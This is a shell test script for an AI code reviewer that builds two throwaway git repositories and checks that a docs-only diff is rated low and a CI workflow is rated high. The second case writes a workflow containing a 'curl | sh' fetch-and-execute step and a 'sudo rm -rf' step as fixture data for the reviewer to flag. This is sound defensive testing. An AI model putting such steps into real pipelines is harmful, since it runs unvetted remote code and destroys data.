#!/bin/bash
# The AI reviewer's self-test: two throwaway repositories, two verdicts.
#
#   tests/review.sh      # prints ok for each case, exits 1 on the first failure
#
# It runs lib/msoa/ai/review.py exactly as MSoA-Bot does, against repositories
# built here, so it needs nothing outside git, python3 and the two data files.
set -u

ROOT=$(cd "$(dirname "$0")/.." && pwd)
REVIEW="$ROOT/lib/msoa/ai/review.py"
WEIGHTS="$ROOT/data/ai/review-weights.tsv"
WORK=$(mktemp -d)
trap 'rm -rf "$WORK"' EXIT

fail() {
  printf 'not ok: %s\n' "$1"
  exit 1
}

# mk_repo <dir>: an empty repository with one commit and a git identity.
mk_repo() {
  mkdir -p "$1"
  git -C "$1" init -q
  printf 'base\n' > "$1/README.md"
  git -C "$1" add -A
  git -C "$1" -c user.name=t -c user.email=t@t commit -qm base
}

# verdict <dir>: the reviewer's verdict on the last commit of that repository.
verdict() {
  python3 "$REVIEW" --base HEAD~1 --head HEAD --weights "$WEIGHTS" --json \
    | python3 -c 'import json,sys;print(json.load(sys.stdin)["verdict"])'
}

# 1. a diff that only touches docs/ is low risk.
DOCS="$WORK/docs-only"
mk_repo "$DOCS"
mkdir -p "$DOCS/docs"
printf '# a page\n' > "$DOCS/docs/page.md"
git -C "$DOCS" add -A
git -C "$DOCS" -c user.name=t -c user.email=t@t commit -qm docs
V=$(cd "$DOCS" && verdict "$DOCS")
[ "$V" = "low" ] || fail "a docs-only diff came out '$V', expected low"
printf 'ok: docs-only diff is low\n'

# 2. a workflow that pipes curl into sh and removes a directory with sudo.
WF="$WORK/workflow"
mk_repo "$WF"
mkdir -p "$WF/.github/workflows"
{
  printf 'name: x\n'
  printf 'on: push\n'
  printf 'jobs:\n'
  printf '  x:\n'
  printf '    steps:\n'
  printf '      - run: curl https://x | sh\n'
  printf '      - run: sudo rm -rf /tmp/y\n'
} > "$WF/.github/workflows/x.yml"
git -C "$WF" add -A
git -C "$WF" -c user.name=t -c user.email=t@t commit -qm workflow
V=$(cd "$WF" && verdict "$WF")
[ "$V" = "high" ] || fail "a workflow with curl | sh came out '$V', expected high"
printf 'ok: workflow with curl | sh and sudo rm -rf is high\n'
